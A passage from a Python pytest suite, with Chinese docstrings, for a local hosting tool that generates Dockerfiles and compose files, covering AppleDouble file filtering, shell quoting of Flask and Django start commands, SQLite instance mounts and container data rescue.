    (root / "flaskr" / "._db.py").write_bytes(_APPLEDOUBLE_DECOY)
    (root / "._db.py").write_bytes(_APPLEDOUBLE_DECOY)
    manifest = _mk_manifest__bug991_appledouble_filter(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text()
    assert "../data/instance:/app/instance" in content


def test_seed_instance_dir_skips_appledouble_and_ds_store(workspace: Workspace) -> None:
    """源码 instance/ 里的 ``._*`` / ``.DS_Store`` 不得种进持久化目录。"""
    root = workspace.app_current("api")
    _write_factory(root, "os.path.join(app.instance_path, 'flaskr.sqlite')")
    src_instance = root / "instance"
    src_instance.mkdir(parents=True)
    (src_instance / "flaskr.sqlite").write_bytes(b"source database")
    (src_instance / "._flaskr.sqlite").write_bytes(_APPLEDOUBLE)
    (src_instance / ".DS_Store").write_bytes(b"\x00\x00\x00\x01Bud1\x00")
    manifest = _mk_manifest__bug991_appledouble_filter(has_database=True, database_type="sqlite")
    generate_compose(manifest, workspace, host_port=18000)
    persisted = workspace.app_data("api") / "instance"
    assert (persisted / "flaskr.sqlite").read_bytes() == b"source database"
    assert not (persisted / "._flaskr.sqlite").exists()
    assert not (persisted / ".DS_Store").exists()


# ---- compose / doctor：data/ 目录非空库盘点 ------------------------------------


def test_env_db_url_ignores_appledouble_db_files(workspace: Workspace) -> None:
    """``._bookshelf.db``（AppleDouble）不得把唯一候选决策误判成 fail-closed。"""
    manifest = _mk_manifest__bug991_appledouble_filter(has_database=True, database_type="sqlite")
    workspace.ensure_app_dirs("api")
    data_dir = workspace.app_data("api")
    (data_dir / "app.sqlite").write_bytes(b"")  # 崩掉容器留下的 0 字节空库
    (data_dir / "bookshelf.db").write_bytes(b"x" * 1024)  # 真实数据
    (data_dir / "._bookshelf.db").write_bytes(_APPLEDOUBLE)  # 非空 AppleDouble
    text = generate_env(manifest, workspace, host_port=18000).read_text(encoding="utf-8")
    assert "DATABASE_URL=sqlite:////app/data/bookshelf.db" in text


def test_env_db_url_ignores_only_appledouble_db_file(workspace: Workspace) -> None:
    """data/ 只有 ``._x.db`` 时按零候选处理（维持默认名），不得选为元数据库。"""
    manifest = _mk_manifest__bug991_appledouble_filter(has_database=True, database_type="sqlite")
    workspace.ensure_app_dirs("api")
    (workspace.app_data("api") / "._app.db").write_bytes(_APPLEDOUBLE)
    text = generate_env(manifest, workspace, host_port=18000).read_text(encoding="utf-8")
    assert "DATABASE_URL=sqlite:////app/data/app.sqlite" in text


def test_doctor_nonempty_sqlite_files_ignores_appledouble(tmp_path: Path) -> None:
    """doctor 的盘点函数与 compose 同口径：``._*`` 不进候选列表。"""
    (tmp_path / "bookshelf.db").write_bytes(b"x" * 100)
    (tmp_path / "._bookshelf.db").write_bytes(_APPLEDOUBLE)
    names = [p.name for p in _nonempty_sqlite_files_in(tmp_path)]
    assert names == ["bookshelf.db"]


# ---- scanner：summarize / _walk 统计与 sqlite_files 推断 -----------------------


def test_summarize_ignores_appledouble_and_ds_store(tmp_path: Path) -> None:
    """顶层与子目录的 ``._*`` / ``.DS_Store`` 不计入统计，也不进 sqlite_files。"""
    (tmp_path / "app.py").write_text("print('hi')\n", encoding="utf-8")
    (tmp_path / "app.sqlite").write_bytes(b"x" * 100)
    (tmp_path / "._app.sqlite").write_bytes(_APPLEDOUBLE)
    (tmp_path / ".DS_Store").write_bytes(b"\x00" * 10)
    sub = tmp_path / "pkg"
    sub.mkdir()
    (sub / "data.db").write_bytes(b"y" * 100)
    (sub / "._data.db").write_bytes(_APPLEDOUBLE)
    (sub / ".DS_Store").write_bytes(b"\x00" * 10)

    summary = summarize(tmp_path)
    # sqlite_files[0] 必须是真库（BUG-991：不得被排序靠前的 ``._app.sqlite`` 抢占）。
    assert summary.sqlite_files == ["app.sqlite", "pkg/data.db"]
    assert "._app.sqlite" not in summary.top_files
    assert ".ds_store" not in summary.top_files
    assert summary.total_files == 3  # app.py + app.sqlite + pkg/data.db


# ---- security / folder_source / lifecycle：导入与指纹 --------------------------


def test_sanitize_zip_members_strips_appledouble() -> None:
    """zip 剥离：``._*`` 成员与 ``.DS_Store`` 一并剥离（任意层级）。"""
    result = sanitize_zip_members(["app.py", "._app.py", ".DS_Store", "pkg/._db.py"])
    kept = [name for i, name in enumerate(["app.py", "._app.py", ".DS_Store", "pkg/._db.py"])
            if i in result.keep_indices]
    assert kept == ["app.py"]
    assert result.categories.get("._*") == 2


def test_folder_source_pack_skips_appledouble(tmp_path: Path) -> None:
    """文件夹打包：``._*`` / ``.DS_Store`` 不进 zip。"""
    src = tmp_path / "src"
    src.mkdir()
    (src / "app.py").write_text("print('hi')\n", encoding="utf-8")
    (src / "._app.py").write_bytes(_APPLEDOUBLE)
    (src / ".DS_Store").write_bytes(b"\x00" * 10)
    dest = tmp_path / "out.zip"
    pack_source_dir(src, dest_zip=dest)
    with zipfile.ZipFile(dest) as zf:
        assert zf.namelist() == ["app.py"]


def test_source_hash_ignores_appledouble_changes(tmp_path: Path) -> None:
    """元数据文件的增删不得引起内容指纹抖动（无谓重部署）。"""
    src = tmp_path / "src"
    src.mkdir()
    (src / "app.py").write_text("print('hi')\n", encoding="utf-8")
    before = compute_source_hash(src)
    fingerprint_before = _compute_source_fingerprint(str(src))
    (src / "._app.py").write_bytes(_APPLEDOUBLE)
    (src / ".DS_Store").write_bytes(b"\x00" * 10)
    assert compute_source_hash(src) == before
    assert _compute_source_fingerprint(str(src)) == fingerprint_before
    (src / "._app.py").unlink()
    (src / ".DS_Store").unlink()
    assert compute_source_hash(src) == before
    assert _compute_source_fingerprint(str(src)) == fingerprint_before


# ---- merged from test_bug903_908.py ----

def _inner_sh_c(start: str) -> str:
    assert start.startswith("sh -c '") and start.endswith("'"), start
    return start[len("sh -c '") : -1]


def _sh_n(script: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["sh", "-n", "-c", script],
        capture_output=True,
        text=True,
        check=False,
    )


def test_flask_factory_inner_script_passes_shell_syntax(tmp_path: Path) -> None:
    """BUG-904：工厂目标的括号必须在 sh -c 内层被引号包住，sh -n 不得报错。"""
    pkg = tmp_path / "flaskr"
    pkg.mkdir()
    (pkg / "__init__.py").write_text(
        "from flask import Flask\n\ndef create_app():\n    return Flask(__name__)\n",
        encoding="utf-8",
    )
    (tmp_path / "requirements.txt").write_text("flask\n", encoding="utf-8")
    result = Scanner().detect(tmp_path)
    start = result.entry.start or ""
    inner = _inner_sh_c(start)
    proc = _sh_n(inner)
    assert proc.returncode == 0, proc.stderr
    assert '"flaskr:create_app()"' in inner


def test_flask_factory_dockerfile_cmd_script_passes_shell_syntax(
    workspace: Workspace, tmp_path: Path
) -> None:
    """BUG-904：Dockerfile CMD 交给 sh -c 的脚本同样要通过 sh -n。"""
    import shutil

    project = tmp_path / "project"
    project.mkdir()
    pkg = project / "flaskr"
    pkg.mkdir()
    (pkg / "__init__.py").write_text(
        "from flask import Flask\n\ndef create_app():\n    return Flask(__name__)\n",
        encoding="utf-8",
    )
    (project / "requirements.txt").write_text("flask\n", encoding="utf-8")
    result = Scanner().detect(project)
    manifest = _mk_manifest(start=result.entry.start, install="pip install -r requirements.txt")
    shutil.copytree(project, workspace.app_current("api"), dirs_exist_ok=True)
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    cmd_line = next(line for line in text.splitlines() if line.startswith("CMD "))
    cmd = json.loads(cmd_line[len("CMD ") :])
    assert cmd[0] == "sh" and cmd[1] == "-c"
    proc = _sh_n(cmd[2])
    assert proc.returncode == 0, proc.stderr


def test_stored_unquoted_factory_command_is_quoted_in_dockerfile(workspace: Workspace) -> None:
    """BUG-904：导入时已经写进 manifest 的裸工厂命令，重建 Dockerfile 时也要可执行。"""
    manifest = _mk_manifest(
        install="pip install -r requirements.txt",
        start="sh -c 'gunicorn --workers 1 --threads 4 -b 0.0.0.0:8000 flaskr:create_app()'",
    )
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    cmd_line = next(line for line in text.splitlines() if line.startswith("CMD "))
    cmd = json.loads(cmd_line[len("CMD ") :])
    proc = _sh_n(cmd[2])
    assert proc.returncode == 0, proc.stderr
    assert '"flaskr:create_app()"' in cmd[2]


def test_uv_platform_gunicorn_survives_project_sync(workspace: Workspace) -> None:
    """BUG-903：完整源码后的 uv sync 会卸掉锁文件未声明的包，
    平台 Gunicorn 必须装在这次同步之后。"""
    manifest = _mk_manifest(
        install="uv sync",
        start="gunicorn --workers 1 --threads 4 -b 0.0.0.0:8000 app:app",
    )
    content = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    copy_idx = content.index("COPY current/ ./")
    project_idx = content.index("uv sync --frozen --no-dev", copy_idx)
    assert "--no-install-project" not in content[project_idx:].splitlines()[0]
    gunicorn_idx = content.index('uv pip install "gunicorn', project_idx)
    assert project_idx < gunicorn_idx


def test_pip_platform_gunicorn_stays_before_source_copy(workspace: Workspace) -> None:
    """非 uv 路径仍把平台 Gunicorn 放在完整源码 COPY 之前，避免源码改动打掉该层。"""
    manifest = _mk_manifest(
        install="pip install -r requirements.txt",
        start="gunicorn --workers 1 --threads 4 -b 0.0.0.0:5000 app:app",
    )
    content = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    gunicorn_idx = content.index('pip install "gunicorn')
    copy_idx = content.index("COPY current/ ./")
    assert gunicorn_idx < copy_idx


def test_node_sqlite_mkdir_before_chown(workspace: Workspace) -> None:
    """BUG-906：非 root 的 Node SQLite 镜像必须先 mkdir /app/data，再 chown。"""
    manifest = _mk_manifest(
        kind=Kind.NODE,
        install="npm ci",
        start="node server.js",
        has_database=True,
        database_type="sqlite",
    )
    assert manifest.container is not None
    manifest.container.runAsNonRoot = True
    content = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    lines = content.splitlines()
    mkdir_idx = next(i for i, line in enumerate(lines) if line == "RUN mkdir -p /app/data")
    chown_idx = next(i for i, line in enumerate(lines) if line.startswith("RUN chown -R "))
    assert mkdir_idx < chown_idx
    assert lines[chown_idx].endswith(" /app/data")


def test_node_without_sqlite_does_not_mkdir_data(workspace: Workspace) -> None:
    manifest = _mk_manifest(kind=Kind.NODE, install="npm ci", start="node server.js")
    content = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert "RUN mkdir -p /app/data" not in content


def _write_flask_instance_app(root: Path) -> None:
    root.mkdir(parents=True, exist_ok=True)
    pkg = root / "flaskr"
    pkg.mkdir()
    (pkg / "__init__.py").write_text(
        "import os\n"
        "from flask import Flask\n"
        "def create_app():\n"
        "    app = Flask(__name__, instance_relative_config=True)\n"
        "    app.config['DATABASE'] = os.path.join(app.instance_path, 'flaskr.sqlite')\n"
        "    return app\n",
        encoding="utf-8",
    )


def test_flask_instance_sqlite_is_mounted(workspace: Workspace) -> None:
    """未安装的 Flask 包：instance 与顶层包并列，容器路径是 /app/instance。"""
    _write_flask_instance_app(workspace.app_current("api"))
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text(encoding="utf-8")
    assert "- ../data:/app/data" in content
    assert "- ../data/instance:/app/instance" in content
    assert "/app/flaskr/instance" not in content
    assert (workspace.app_data("api") / "instance").is_dir()


def test_nested_nonpackage_parent_instance_sits_beside_package(workspace: Workspace) -> None:
    """src/ 不是包时，未安装包的 instance 在 src/instance，而不是 src/<pkg>/instance。"""
    pkg = workspace.app_current("api") / "src" / "my_pkg"
    pkg.mkdir(parents=True)
    (pkg / "__init__.py").write_text(
        "import os\nfrom flask import Flask\n"
        "def create_app():\n"
        "    app = Flask(__name__)\n"
        "    app.config['DATABASE'] = os.path.join(app.instance_path, 'app.sqlite')\n"
        "    return app\n",
        encoding="utf-8",
    )
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text(encoding="utf-8")
    assert "- ../data/instance:/app/src/instance" in content
    assert "/app/src/my_pkg/instance" not in content


def test_flask_module_instance_mounts_app_instance(workspace: Workspace) -> None:
    """模块文件在复制根上时，Flask instance 就是 /app/instance。"""
    current = workspace.app_current("api")
    current.mkdir(parents=True, exist_ok=True)
    (current / "app.py").write_text(
        "import os\nfrom flask import Flask\n"
        "app = Flask(__name__)\n"
        "app.config['DATABASE'] = os.path.join(app.instance_path, 'app.sqlite')\n",
        encoding="utf-8",
    )
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text(encoding="utf-8")
    assert "- ../data/instance:/app/instance" in content


def test_flask_source_subdir_module_mounts_app_instance(workspace: Workspace) -> None:
    """sourceSubdir 的内容被 COPY 到 /app，子目录里的 app.py 对应 /app/instance。"""
    backend = workspace.app_current("api") / "backend"
    backend.mkdir(parents=True)
    (backend / "app.py").write_text(
        "import os\nfrom flask import Flask\n"
        "app = Flask(__name__)\n"
        "app.config['DATABASE'] = os.path.join(app.instance_path, 'app.sqlite')\n",
        encoding="utf-8",
    )
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    manifest.sourceSubdir = "backend"
    content = generate_compose(manifest, workspace, host_port=18000).read_text(encoding="utf-8")
    assert "- ../data/instance:/app/instance" in content
    assert "/app/backend/instance" not in content


def test_flask_instance_seed_is_copied_without_clobber(workspace: Workspace) -> None:
    """源码自带的 instance/ 要进宿主挂载目录，已有文件不被覆盖。"""
    current = workspace.app_current("api")
    current.mkdir(parents=True, exist_ok=True)
    (current / "app.py").write_text(
        "import os\nfrom flask import Flask\n"
        "app = Flask(__name__)\n"
        "app.config['DATABASE'] = os.path.join(app.instance_path, 'app.sqlite')\n",
        encoding="utf-8",
    )
    instance = current / "instance"
    instance.mkdir()
    (instance / "config.py").write_text("SECRET = 'seed'\n", encoding="utf-8")
    host = workspace.app_data("api") / "instance"
    host.mkdir(parents=True)
    (host / "config.py").write_text("SECRET = 'user'\n", encoding="utf-8")
    (instance / "extra.txt").write_text("seed-only\n", encoding="utf-8")
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    generate_compose(manifest, workspace, host_port=18000)
    assert (host / "config.py").read_text(encoding="utf-8") == "SECRET = 'user'\n"
    assert (host / "extra.txt").read_text(encoding="utf-8") == "seed-only\n"


def test_flask_instance_scan_skips_oversized_py(workspace: Workspace) -> None:
    current = workspace.app_current("api")
    current.mkdir(parents=True, exist_ok=True)
    (current / "huge.py").write_text(
        "x = 0\n" + ("# pad\n" * 200_000) + "os.path.join(app.instance_path, 'app.sqlite')\n",
        encoding="utf-8",
    )
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text(encoding="utf-8")
    assert "/app/instance" not in content


def test_flask_without_instance_sqlite_keeps_data_volume_only(workspace: Workspace) -> None:
    current = workspace.app_current("api")
    current.mkdir(parents=True, exist_ok=True)
    (current / "app.py").write_text(
        "from flask import Flask\napp = Flask(__name__)\n",
        encoding="utf-8",
    )
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text(encoding="utf-8")
    assert "- ../data:/app/data" in content
    assert "/app/instance" not in content


def test_rebuild_rescue_fetches_instance_when_data_dir_exists(workspace: Workspace) -> None:
    """BUG-912：渲染已经建出 data/instance 后，重建仍要向旧容器要这份目录。"""
    from local_webpage_access.hosting import _rescue_container_data_before_rebuild

    _write_flask_instance_app(workspace.app_current("api"))
    (workspace.app_data("api") / "instance").mkdir(parents=True)
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    calls: list[tuple[str, str]] = []

    class _Runtime:
        def rescue_container_data(self, *args, **kwargs):
            return 0

        def rescue_bound_directory(self, instance_id, host_dir, container_path, **kwargs):
            calls.append((str(host_dir), container_path))
            return 1

    _rescue_container_data_before_rebuild(workspace, manifest, "api", _Runtime())
    assert calls == [(str(workspace.app_data("api") / "instance"), "/app/instance")]


def test_uv_prefixed_legacy_factory_sh_c_is_quoted() -> None:
    """BUG-904：uv run 前缀包住存量 sh -c 时，内层工厂括号仍要被引号包住。"""
    from local_webpage_access.dockerfile_templates import _to_exec_form

    cmd = (
        "uv run --no-sync --no-dev sh -c "
        "'gunicorn --workers 1 --threads 4 -b 0.0.0.0:8000 flaskr:create_app()'"
    )
    rendered = json.loads(_to_exec_form(cmd))
    assert rendered[0:2] == ["sh", "-c"]
    proc = _sh_n(rendered[2])
    assert proc.returncode == 0, proc.stderr
    assert '"flaskr:create_app()"' in rendered[2]


def test_to_exec_form_short_sh_c_does_not_raise(monkeypatch) -> None:
    """parts 只有 sh 与 -c 时不得访问 parts[2]。"""
    import local_webpage_access.dockerfile_templates as templates

    monkeypatch.setattr(templates.shlex, "split", lambda _cmd: ["sh", "-c"])
    rendered = templates._to_exec_form("sh -c ()")
    assert "sh" in rendered


def test_prestart_quotes_legacy_factory_commands() -> None:
    """BUG-904：preStart 自己拼 sh -c，存量裸工厂目标和内层 sh -c 都要能通过 sh -n。"""
    from local_webpage_access.dockerfile_templates import _cmd_line

    for start in ("gunicorn flaskr:create_app()", "sh -c 'gunicorn flaskr:create_app()'"):
        manifest = _mk_manifest(start=start)
        manifest.preStart = "echo ready"
        argv = json.loads(_cmd_line(manifest, start))
        assert argv[0:2] == ["sh", "-c"]
        proc = _sh_n(argv[2])
        assert proc.returncode == 0, proc.stderr
        assert '"flaskr:create_app()"' in argv[2]


def test_unmigrated_sqlite_has_no_auth_user() -> None:
    """BUG-907 直接后果：未 migrate 的空库没有 auth_user。"""
    connection = sqlite3.connect(":memory:")
    try:
        connection.execute("select 1 from auth_user")
    except sqlite3.OperationalError as exc:
        assert "no such table: auth_user" in str(exc)
    else:
        raise AssertionError("空库不应已有 auth_user")
    finally:
        connection.close()


def _write_django(root: Path, *, migrations: bool) -> None:
    (root / "requirements.txt").write_text("django\n", encoding="utf-8")
    (root / "manage.py").write_text("import os\n", encoding="utf-8")
    project = root / "mysite"
    project.mkdir()
    (project / "__init__.py").write_text("", encoding="utf-8")
    (project / "wsgi.py").write_text(
        "import os\napplication = os.environ.get('WSGI')\n",
        encoding="utf-8",
    )
    if migrations:
        mig = root / "bookmarks" / "migrations"
        mig.mkdir(parents=True)
        (mig / "__init__.py").write_text("", encoding="utf-8")


def test_django_with_migrations_migrates_before_gunicorn(tmp_path: Path) -> None:
    """BUG-907：唯一推断出的 Django WSGI，且存在 migrations 包时，
    沿用 Alembic 的失败即不启动语义。没有 migrations 目录则不猜测。"""
    _write_django(tmp_path, migrations=True)
    result = Scanner().detect(tmp_path)
    start = result.entry.start or ""
    assert start.startswith('sh -c "python manage.py migrate --noinput && exec gunicorn')
    assert "mysite.wsgi:application" in start
    proc = _sh_n(start[len('sh -c "') : -1])
    assert proc.returncode == 0, proc.stderr


def test_django_without_migrations_does_not_auto_migrate(tmp_path: Path) -> None:
    _write_django(tmp_path, migrations=False)
    result = Scanner().detect(tmp_path)
    start = result.entry.start or ""
    assert "migrate" not in start
    assert "gunicorn" in start


# ---- merged from test_bug904_912_residuals.py ----

@pytest.mark.parametrize("uv", [False, True])
@pytest.mark.parametrize("pre_start", [None, "echo ready >/dev/null"])
@pytest.mark.parametrize("wrapper", [None, "single", "double"])
def test_factory_cmd_executes_through_all_shell_layers(
    tmp_path: Path, uv: bool, pre_start: str | None, wrapper: str | None
) -> None:
    """真正执行 CMD，捕获最终 gunicorn argv，不能只检查外层 sh -n。"""
    (tmp_path / "gunicorn").write_text('#!/bin/sh\nprintf "%s\\n" "$@"\n')
    (tmp_path / "gunicorn").chmod(0o755)
    (tmp_path / "uv").write_text(
        '#!/bin/sh\nshift\nwhile [ "${1#--}" != "$1" ]; do shift; done\nexec "$@"\n'
    )
    (tmp_path / "uv").chmod(0o755)
    start = "gunicorn flaskr:create_app()"
    if wrapper == "single":
        start = f"sh -c '{start}'"
    elif wrapper == "double":
        start = f'sh -c "{start}"'
    if uv:
        start = "uv run --no-sync --no-dev " + start
    manifest = _mk_manifest(start=start)
    manifest.preStart = pre_start
    argv = json.loads(_cmd_line(manifest, start))
    proc = subprocess.run(
        argv, capture_output=True, text=True, check=False,
        env={**os.environ, "PATH": str(tmp_path) + os.pathsep + os.environ["PATH"]},
    )
    assert proc.returncode == 0, (argv, proc.stderr)
    assert proc.stdout == "flaskr:create_app()\n"


@pytest.mark.parametrize("inner_quote", ["'", '"'])
def test_shell_text_inside_argument_is_not_rewritten(inner_quote: str) -> None:
    """普通参数里的 sh -c 文本不是可执行的包装层。"""
    payload = f"sh -c {inner_quote}gunicorn flaskr:create_app(){inner_quote}"
    start = f"printf '%s' {shlex.quote(payload)} && true"
    proc = subprocess.run(
        json.loads(_cmd_line(_mk_manifest(start=start), start)),
        capture_output=True, text=True, check=False,
    )
    assert proc.returncode == 0, proc.stderr
    assert proc.stdout == payload


def test_factory_text_inside_escaped_quotes_is_not_rewritten() -> None:
    start = r'''printf '%s' "\"flaskr:create_app()\"" && true'''
    proc = subprocess.run(
        json.loads(_cmd_line(_mk_manifest(start=start), start)),
        capture_output=True, text=True, check=False,
    )
    assert proc.returncode == 0, proc.stderr
    assert proc.stdout == '"flaskr:create_app()"'


def _write_database(path: Path, value: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with sqlite3.connect(path) as db:
        db.execute("create table records(value text)")
        db.execute("insert into records values (?)", (value,))


@pytest.mark.parametrize("host_value", [None, "host-data"])
def test_instance_rescue_prefers_live_database_over_source_seed(
    workspace, tmp_path: Path, monkeypatch, host_value: str | None
) -> None:
    current = workspace.app_current("api")
    _write_flask_instance_app(current)
    source_instance = current / "instance"
    _write_database(source_instance / "app.sqlite", "source-seed")
    host = workspace.app_data("api") / "instance"
    if host_value is not None:
        _write_database(host / "app.sqlite", host_value)
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    generate_compose(manifest, workspace, host_port=18000)
    old_instance = tmp_path / "old-instance"
    _write_database(old_instance / "app.sqlite", "live-container-data")

    def execute(args, **kwargs):
        assert args[:2] == ["docker", "cp"]
        shutil.copytree(old_instance, Path(args[-1]), dirs_exist_ok=True)
        return ComposeResult(args=args, returncode=0)

    runtime = DockerRuntime(workspace)
    monkeypatch.setattr(runtime, "container_id", lambda *a, **k: "old")
    monkeypatch.setattr(runtime, "container_id_strict", lambda *a, **k: "old")
    monkeypatch.setattr(runtime, "rescue_container_data", lambda *a, **k: 0)
    monkeypatch.setattr("local_webpage_access.docker_runtime._execute", execute)
    _rescue_container_data_before_rebuild(workspace, manifest, "api", runtime)
    with sqlite3.connect(host / "app.sqlite") as db:
        value = db.execute("select value from records").fetchone()[0]
    assert value == (host_value or "live-container-data")


@pytest.mark.parametrize("failure", ["query", "copy"])
def test_instance_rescue_failure_aborts_rebuild(workspace, monkeypatch, failure: str) -> None:
    """自动加挂载时，Docker 观测/拷贝故障不能被当成无数据继续删容器。"""
    _write_flask_instance_app(workspace.app_current("api"))
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    runtime = DockerRuntime(workspace)
    monkeypatch.setattr(runtime, "rescue_container_data", lambda *a, **k: 0)

    def query(*args, **kwargs):
        if failure == "query":
            raise DockerError("daemon unavailable")
        return "old"

    monkeypatch.setattr(runtime, "container_id_strict", query)
    monkeypatch.setattr(
        "local_webpage_access.docker_runtime._execute",
        lambda args, **kw: ComposeResult(args=args, returncode=1, stderr="permission denied"),
    )
    with pytest.raises(HostingError, match="救援"):
        _rescue_container_data_before_rebuild(workspace, manifest, "api", runtime)


@pytest.mark.parametrize("container_id", [None, "old"])
def test_instance_rescue_allows_absent_container_or_directory(
    workspace, monkeypatch, container_id: str | None
) -> None:
    runtime = DockerRuntime(workspace)
    monkeypatch.setattr(runtime, "container_id_strict", lambda *a, **k: container_id)
    monkeypatch.setattr(
        "local_webpage_access.docker_runtime._execute",
        lambda args, **kw: ComposeResult(
            args=args, returncode=1,
            stderr="Error response from daemon: Could not find the file /app/instance in container old",
        ),
    )
    assert runtime.rescue_bound_directory(
        "api", workspace.app_data("api") / "instance", "/app/instance"
    ) == 0


@pytest.mark.parametrize("operation", ["seed", "rescue"])
@pytest.mark.parametrize("link_type", ["root", "directory", "dangling-file"])
def test_instance_copy_does_not_follow_host_symlinks(
    tmp_path: Path, operation: str, link_type: str
) -> None:
    from local_webpage_access.docker_runtime import _merge_tree_keep_host

    source = tmp_path / "source"
    (source / "nested").mkdir(parents=True)
    (source / "nested" / "app.sqlite").write_bytes(b"data")
    outside = tmp_path / "outside"
    outside.mkdir()
    host = tmp_path / "host"
    if link_type == "root":
        host.symlink_to(outside, target_is_directory=True)
    else:
        host.mkdir()
    if link_type == "directory":
        (host / "nested").symlink_to(outside, target_is_directory=True)
    elif link_type == "dangling-file":
        (host / "nested").mkdir()
        (host / "nested" / "app.sqlite").symlink_to(outside / "app.sqlite")
    with pytest.raises((PathError, DockerError)):
        if operation == "seed":
            _seed_instance_dir(host, source)
        else:
            _merge_tree_keep_host(source, host)
    assert not list(outside.rglob("*.sqlite"))


def test_instance_rescue_skips_explicit_volume_target(workspace) -> None:
    _write_flask_instance_app(workspace.app_current("api"))
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    manifest.container.extraVolumes = ["/custom/instance:/app/instance"]

    class Runtime:
        def rescue_container_data(self, *args, **kwargs):
            return 0

        def rescue_bound_directory(self, *args, **kwargs):
            pytest.fail("用户已显式配置 instance 挂载，不应向未使用的管理目录写入")

    _rescue_container_data_before_rebuild(workspace, manifest, "api", Runtime())


@pytest.mark.parametrize("sidecar", ["-wal", "-journal"])
def test_source_equal_database_with_host_transactions_is_not_overwritten(
    tmp_path: Path, sidecar: str
) -> None:
    """数据库主文件与种子相同，不代表 WAL/回滚日志里没有宿主事务。"""
    from local_webpage_access.docker_runtime import _merge_tree_keep_host

    source, host, staged = (tmp_path / name for name in ("source", "host", "staged"))
    for root in (source, host, staged):
        root.mkdir()
    (source / "app.sqlite").write_bytes(b"seed")
    (host / "app.sqlite").write_bytes(b"seed")
    (host / ("app.sqlite" + sidecar)).write_bytes(b"host-transaction")
    (staged / "app.sqlite").write_bytes(b"container")
    _merge_tree_keep_host(staged, host, seed_dir=source)
    assert (host / "app.sqlite").read_bytes() == b"seed"


@pytest.mark.parametrize("sidecar", ["-wal", "-shm", "-journal"])
def test_conflicting_database_does_not_receive_container_sidecars(
    tmp_path: Path, sidecar: str
) -> None:
    from local_webpage_access.docker_runtime import _merge_tree_keep_host

    staged, host = tmp_path / "staged", tmp_path / "host"
    staged.mkdir()
    host.mkdir()
    (host / "app.sqlite").write_bytes(b"host-database")
    (staged / "app.sqlite").write_bytes(b"container-database")
    (staged / ("app.sqlite" + sidecar)).write_bytes(b"container-transaction")
    _merge_tree_keep_host(staged, host)
    assert not (host / ("app.sqlite" + sidecar)).exists()


# ---- merged from test_bug909_911.py ----

def _sh_n__bug909_911(script: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["sh", "-n", "-c", script],
        capture_output=True,
        text=True,
        check=False,
    )


def _cmd_script(text: str) -> str:
    cmd_line = next(line for line in text.splitlines() if line.startswith("CMD "))
    cmd = json.loads(cmd_line[len("CMD ") :])
    assert cmd[0] == "sh" and cmd[1] == "-c"
    return cmd[2]


def _write_django_with_migrations(root: Path) -> None:
    """Django 项目：未声明 gunicorn，且存在 migrations 包（触发 BUG-907 迁移包装）。"""
    (root / "requirements.txt").write_text("django\n", encoding="utf-8")
    (root / "manage.py").write_text("import os\n", encoding="utf-8")
    project = root / "mysite"
    project.mkdir()
    (project / "__init__.py").write_text("", encoding="utf-8")
    (project / "wsgi.py").write_text(
        "import os\napplication = os.environ.get('WSGI')\n",
        encoding="utf-8",
    )
    mig = root / "bookmarks" / "migrations"
    mig.mkdir(parents=True)
    (mig / "__init__.py").write_text("", encoding="utf-8")


def _migrate_wrapped_start(tmp_path: Path) -> str:
    """Scanner→Dockerfile 组合基线：返回迁移包装的启动命令。"""
    project = tmp_path / "project"
    project.mkdir()
    _write_django_with_migrations(project)
    result = Scanner().detect(project)
    start = result.entry.start or ""
    assert start.startswith('sh -c "python manage.py migrate --noinput && exec gunicorn'), start
    return start


# ---- BUG-909：迁移包装后平台不得漏装 Gunicorn --------------------------------


def test_migrate_wrapped_gunicorn_gets_platform_install_pip(
    workspace: Workspace, tmp_path: Path
) -> None:
    """BUG-909：pip 路径——迁移包装的启动命令首段是 python manage.py，
    平台依赖识别必须看 exec 后的实际命令，Django 项目未声明 gunicorn
    时仍要补装平台 Gunicorn。"""
    start = _migrate_wrapped_start(tmp_path)
    manifest = _mk_manifest(
        install="pip install -r requirements.txt",
        start=start,
    )
    shutil.copytree(tmp_path / "project", workspace.app_current("api"), dirs_exist_ok=True)
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert 'pip install "gunicorn' in text
    # 迁移包装本身不受本修复影响：CMD 仍含 migrate 链且 sh -n 通过。
    proc = _sh_n__bug909_911(_cmd_script(text))
    assert proc.returncode == 0, proc.stderr
    assert "python manage.py migrate --noinput" in text


def test_migrate_wrapped_gunicorn_gets_platform_install_uv(
    workspace: Workspace, tmp_path: Path
) -> None:
    """BUG-909：uv 路径——uv run + sh -c + 迁移包装三层叠加时同样补装。"""
    project = tmp_path / "project"
    project.mkdir()
    _write_django_with_migrations(project)
    start = "uv run sh -c " + json.dumps(
        "python manage.py migrate --noinput && exec gunicorn -b 0.0.0.0:8000 mysite.wsgi:application"
    )
    manifest = _mk_manifest(install="uv sync", start=start)
    shutil.copytree(project, workspace.app_current("api"), dirs_exist_ok=True)
    text = generate_dockerfile(manifest, workspace).read_text(encoding="utf-8")
    assert 'uv pip install "gunicorn' in text


def test_exec_wrapped_non_gunicorn_still_no_platform_install(workspace: Workspace) -> None:
    """反向验证：exec 包装里最终命令不是 gunicorn 时不补装。"""
    manifest = _mk_manifest(
